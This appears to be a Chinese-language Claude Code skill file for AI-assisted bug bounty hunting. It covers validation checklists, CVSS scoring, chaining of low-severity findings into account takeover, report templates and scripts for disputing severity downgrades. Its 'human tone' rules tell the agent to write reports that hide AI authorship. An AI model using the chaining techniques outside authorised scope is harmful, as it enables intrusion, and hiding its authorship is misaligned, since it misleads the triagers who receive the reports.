### 闸门 0：现实检查（30 秒）

```
[ ] The bug is real -- confirmed with actual HTTP requests, not just code reading
[ ] The bug is in scope -- checked program scope explicitly
[ ] I can reproduce it from scratch (not just once)
[ ] I have evidence (screenshot, response, video)
```

### 闸门 1：影响验证（2 分钟）

```
[ ] I can answer: "What can an attacker DO that they couldn't before?"
[ ] The answer is more than "see non-sensitive data"
[ ] There's a real victim: another user's data, company's data, financial loss
[ ] I'm not relying on the user doing something unlikely
```

### 闸门 2：去重检查（5 分钟）

```
[ ] Searched HackerOne Hacktivity for this program + similar bug title
[ ] Searched GitHub issues for target repo
[ ] Read the most recent 5 disclosed reports for this program
[ ] This is not a "known issue" in their changelog or public docs
```

### 闸门 3：报告质量（10 分钟）

```
[ ] Title: One sentence, contains vuln class + location + impact
[ ] Steps to reproduce: Copy-pasteable HTTP request
[ ] Evidence: Screenshot/video showing actual impact (not just 200 response)
[ ] Severity: Matches CVSS 3.1 score AND program's severity definitions
[ ] Remediation: 1-2 sentences of concrete fix
```

## CVSS 3.1 快速指南

| 因素             | Low (0-3.9) | Medium (4-6.9) | High (7-8.9) | Critical (9-10) |
| ---------------- | ----------- | -------------- | ------------ | --------------- |
| Attack Vector    | Physical    | Local          | Adjacent     | Network         |
| Privileges       | High        | Low            | None         | None            |
| User Interaction | Required    | Required       | None         | None            |
| Impact           | Partial     | Partial        | High         | High (all 3)    |

### 按漏洞类别的典型评分

| 漏洞                 | 典型 CVSS | 严重性   |
| -------------------- | --------- | -------- |
| IDOR（读取 PII）     | 6.5       | Medium   |
| IDOR（写入/删除）    | 7.5       | High     |
| 鉴权绕过 -> 管理员   | 9.8       | Critical |
| 存储型 XSS           | 5.4-8.8   | Med-High |
| SQLi（数据外泄）     | 8.6       | High     |
| SSRF（云元数据）     | 9.1       | Critical |
| 竞态条件（双倍消费） | 7.5       | High     |
| GraphQL 鉴权绕过     | 8.7       | High     |
| JWT none 算法        | 9.1       | Critical |

---

# 总是被拒绝 -- 绝不提交这些

缺少 CSP/HSTS/安全响应头、缺少 SPF/DKIM/DMARC、单独的 GraphQL introspection、无可用 CVE 利用的 banner/版本泄露、非敏感页面上的点击劫持、tabnabbing、CSV 注入、无凭据外泄 PoC 的 CORS 通配符、登出 CSRF、self-XSS、单独的开放重定向、移动端应用中的 OAuth client_secret、仅 DNS ping 的 SSRF、单独的 host 头注入、非关键表单上的无限速、登出时未使会话失效、并发会话、内部 IP 泄露、混合内容、SSL 弱加密套件、单独的缺少 HttpOnly/Secure Cookie 标志、损坏的外部链接、预注册账户接管（通常）、密码字段自动补全。

**N/A 会损害你的有效性比率。Informative 是中性的。只提交通过 7-Question Gate 的内容。**

## 串联后才有条件有效

这些低危发现项在串联后成为有效漏洞：

| 低危发现项     | + 利用链           | = 有效漏洞           |
| -------------- | ------------------ | -------------------- |
| 开放重定向     | + OAuth 授权码窃取 | ATO                  |
| 点击劫持       | + 敏感操作 + PoC   | 账户操作             |
| CORS 通配符    | + 带凭据外泄       | 数据窃取             |
| CSRF           | + 敏感状态变更     | 账户接管             |
| 无限速         | + OTP 爆破         | ATO                  |
| SSRF（仅 DNS） | + 内网访问证明     | 内部网络访问         |
| Host 头注入    | + 密码重置投毒     | ATO                  |
| Self-XSS       | + 登录 CSRF        | 受害者上的存储型 XSS |

---

# 阶段 5：报告

## HackerOne 报告模板

```
Title: [Vuln Class] in [endpoint/feature] leads to [Impact]

## Summary
[2-3 sentences: what it is, where it is, what attacker can do]

## Steps To Reproduce
1. Log in as attacker (account A)
2. Send request: [paste exact request]
3. Observe: [exact response showing the bug]
4. Confirm: [what the attacker gained]

## Supporting Material
[Screenshot / video of exploitation]
[Burp Suite request/response]

## Impact
An attacker can [specific action] resulting in [specific harm].
[Quantify if possible: "This affects all X users" or "Attacker can access Y data"]

## Severity Assessment
CVSS 3.1 Score: X.X ([Severity label])
Attack Vector: Network | Complexity: Low | Privileges: None | User Interaction: None
```

## Bugcrowd 报告模板

```
Title: [Vuln] at [endpoint] -- [Impact in one line]

Bug Type: [IDOR/SSRF/XSS/etc]
Target: [URL or component]
Severity: [P1/P2/P3/P4]

Description:
[Root cause + exact location]

Reproduction:
1. [step]
2. [step]
3. [step]

Impact:
[Concrete business impact]

Fix Suggestion:
[Specific remediation]
```

## 人类语气规则（避免 AI 腔调的写作）

- 句子以影响开头，而不是漏洞名称
- 像向一位聪明的开发者解释一样写，而不是像教科书
- 使用"I"和主动语态："I found that..." 而不是 "A vulnerability was discovered..."
- 一个具体例子胜过三句抽象的话
- 不使用破折号，不使用 "comprehensive/leverage/seamless/ensure"

## 报告标题公式

```
[Bug Class] in [Exact Endpoint/Feature] allows [attacker role] to [impact] [victim scope]
```

**好的标题：**

```
IDOR in /api/v2/invoices/{id} allows authenticated user to read any customer's invoice data
Missing auth on POST /api/admin/users allows unauthenticated attacker to create admin accounts
Stored XSS in profile bio field executes in admin panel -- allows privilege escalation
SSRF via image import URL parameter reaches AWS EC2 metadata service
Race condition in coupon redemption allows same code to be used unlimited times
```

**糟糕的标题：**

```
IDOR vulnerability found
Broken access control
XSS in user input
Security issue in API
```

## 影响声明公式（第一段）

```
An [attacker with X access level] can [exact action] by [method], resulting in [business harm].
This requires [prerequisites] and leaves [detection/reversibility].
```

## 60 秒提交前检查清单

```
[ ] Title follows formula: [Class] in [endpoint] allows [actor] to [impact]
[ ] First sentence states exact impact in plain English
[ ] Steps to Reproduce has exact HTTP request (copy-paste ready)
[ ] Response showing the bug is included (screenshot or response body)
[ ] Two test accounts used (not just one account testing itself)
[ ] CVSS score calculated and included
[ ] Recommended fix is one sentence (not a lecture)
[ ] No typos in the endpoint path or parameter names
[ ] Report is < 600 words (triagers skim long reports)
[ ] Severity claimed matches impact described (don't overclaim)
```

## 严重性升级话术

当赏金被降级时，使用这些反驳话术：

| 项目方说         | 你的反驳                                    |
| ---------------- | ------------------------------------------- |
| "需要认证"       | "攻击者只需要一个免费账户（没有特殊角色）"  |
| "影响有限"       | "影响 [N] 个用户 / [PII 类型] / [$ 金额]"   |
| "已经有人报告过" | "给我看报告编号 -- 我搜索过，没有找到"      |
| "这是设计如此"   | "给我看说明这是预期行为的文档"              |
| "CVSS 评分低"    | "CVSS 不考虑业务影响 -- 攻击者可以窃取 [X]" |

---

# 资源

## 漏洞赏金平台

- [HackerOne Hacktivity](https://hackerone.com/hacktivity) -- 已公开披露报告
- [Bugcrowd Crowdstream](https://bugcrowd.com/crowdstream) -- 公开发现项
- [Intigriti Leaderboard](https://www.intigriti.com/researcher/leaderboard)

## 学习

- [PortSwigger Web Academy](https://portswigger.net/web-security) -- 免费漏洞实验室（最佳）
- [HackTricks](https://book.hacktricks.xyz) -- 攻击技术参考
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings) -- payload 参考
- [Solodit](https://solodit.cyfrin.io) -- 50K+ 可搜索审计发现项（Web3）
- [ProjectDiscovery Chaos](https://chaos.projectdiscovery.io) -- 免费子域名数据集

## 词表

- [SecLists](https://github.com/danielmiessler/SecLists) -- 全面的词表
- [HowToHunt](https://github.com/KathanP19/HowToHunt) -- 分步漏洞挖掘指南
- [DefaultCreds](https://github.com/ihebski/DefaultCreds-cheat-sheet) -- 默认凭据

## payload 数据库

- [XSSHunter](https://xsshunter.trufflesecurity.com/) -- 盲 XSS 检测
- [interactsh](https://app.interactsh.com) -- OOB 回调服务器

---

# 安装（Claude Code 技能）

本技能随 Claude-BugHunter 包一起分发 — 请安装整个包，不要单独
获取本文件：

```bash
# Plugin (recommended)
/plugin marketplace add elementalsouls/Claude-BugHunter
/plugin install claude-bughunter@elementalsouls

# or clone + run the installer
git clone https://github.com/elementalsouls/Claude-BugHunter.git
cd Claude-BugHunter && bash scripts/install.sh
```

之后，当你询问漏洞赏金、侦察或漏洞挖掘时，本技能会自动加载。

---

## 相关技能与利用链

- **`bb-methodology`** — 当挖掘会话开始且用户"不知道该做什么"时使用。工作流原语：本技能是编排者；`bb-methodology` 是它路由到的 5 阶段工作流。先加载 `bb-methodology`，然后本技能指出与主题匹配的 hunt-* 技能。
- **`hunt-dispatch`** — 当已确认 PART 0 模式（红队 / WAPT）时使用。工作流原语：本技能的"我该做什么"路由会把平台指纹 + 技能集加载交给 `hunt-dispatch`。
- **`web2-recon`** + **`offensive-osint`** — 当阶段 1（侦察）开始时使用。工作流原语：本技能的"标准侦察流水线"一节把实际执行委托给 `web2-recon`，把操作工具库（探测 / 词表 / 正则）委托给 `offensive-osint`。
- **`triage-validation`** + **`report-writing`** — 当一个发现项完成阶段 4 时使用。工作流原语：本技能路由到 `triage-validation`（7Q 闸门）→ 只有全部 7 项通过后，才移交给 `report-writing` 撰写特定平台格式的正文。

---

## 操作者备注（Claude-BugHunter）

> 在引入的基础版本之上，由实际评估项目补充的内容。来自真实的
> 授权评估项目 + 本仓库 31+ 个技能领域现场测试的阶段 2 验证。上游
> 方法论讲的是 WHAT（做什么）；这一层讲的是 WHEN-IT-ACTUALLY-WORKS
> （何时真正有效）以及 FAILURE-MODES（失败模式）。

### 何时使用编排者，何时直接使用技能

编排者（本技能）适用于"我还不知道要挖掘哪类漏洞"的情况。如果你已经确定了候选目标——"响应把我的 Host 头回显到 JavaScript src URL 中，这是缓存投毒"——直接加载 `hunt-cache-poison`。编排者的价值在于从模糊意图（"这里有个 chatbot，我该测什么"）到具体技能集（`hunt-llm-ai` + `hunt-api-misconfig`）的初始路由。

拿不准时：对任何新目标都先打开编排者，让它路由，然后关闭编排者，在已加载的技能中工作。不要在整个会话中一直加载编排者——它会占用本可用于存放实际探测结果的上下文窗口。

### 常见误用：同时加载所有 hunt-* 技能

本仓库有 30+ 个 hunt-* 技能。每个都占用不小的上下文空间。编排者的职责是按主题匹配挑选 2-3 个，而不是把整个库都倒出来。如果用户说"挖掘这个 SaaS 应用"，不要加载每一个 hunt-* 技能 — 选 `web2-recon` + `hunt-idor` + `hunt-api-misconfig`（SaaS 典型三件套）然后停止。只有当侦察结果提示某个特定附加类别时才添加更多（例如发现 GraphQL 端点 → 添加 `hunt-graphql`）。

### 与 hunt-dispatch 的集成

本技能按**漏洞类别**（主题匹配）路由。本仓库新增的 `hunt-dispatch` 技能按**评估模式**（红队 vs WAPT，黑盒 vs 灰盒）路由。它们组合使用：

1. 用户说"挖掘 example.com"
2. `bb-methodology` 的 PART 0 确认模式（例如，漏洞赏金黑盒）
3. `hunt-dispatch` 加载特定平台的攻击画像
4. 本编排者（`bug-bounty`）在所选画像内指出按主题匹配的 hunt-* 技能

不要跳过任一步骤。模式决定什么算发现项；主题决定适用哪些技术。

### 评估项目脚手架

`/hunt` 斜杠命令与 `hunt <target>` shell 辅助命令（见本仓库的 `cmd/` 目录）会预先创建评估项目脚手架：

- `targets/<target>/scope.md` — 声明的范围，从项目页面粘贴而来
- `targets/<target>/findings/` — 每个已验证发现项一个 MD 文件
- `targets/<target>/evidence/` — HAR、截图、脱敏的 curl 记录
- `targets/<target>/submissions.txt` — 已提交报告 URL 及状态日志
- `targets/<target>/recon/` — `subfinder | dnsx | httpx | katana` 的输出

从一开始就使用脚手架。组织混乱的评估项目会丢失发现项——第 2 小时某个当时看起来不重要、直到第 14 小时才显现价值的探测结果，如果没有记录，就再也找不回来了。

### 编排者出错时

在本仓库 30+ 次阶段 2 验证测试中，编排者在每次测试中都正确自动触发了匹配的技能——零误触发。如果未来在某个目标上编排者路由错误（加载了与主题不符的 hunt-*），原因几乎总是目标技能的 `description:` frontmatter 字段：缺少一个本可匹配用户意图的关键词。修正方向是编辑该技能的 frontmatter `description:` 字段，补上缺失的触发词。不要再增加一层分发逻辑；收紧描述即可。

- **`bb-local-toolkit`** — 当需要知道哪个本地克隆包含完成给定任务所需工具时使用。工作流原语：本技能是一般性的漏洞赏金指导；`bb-local-toolkit` 回答具体的"这台机器上 jhaddix/SecLists 安装在哪里？"之类的问题。
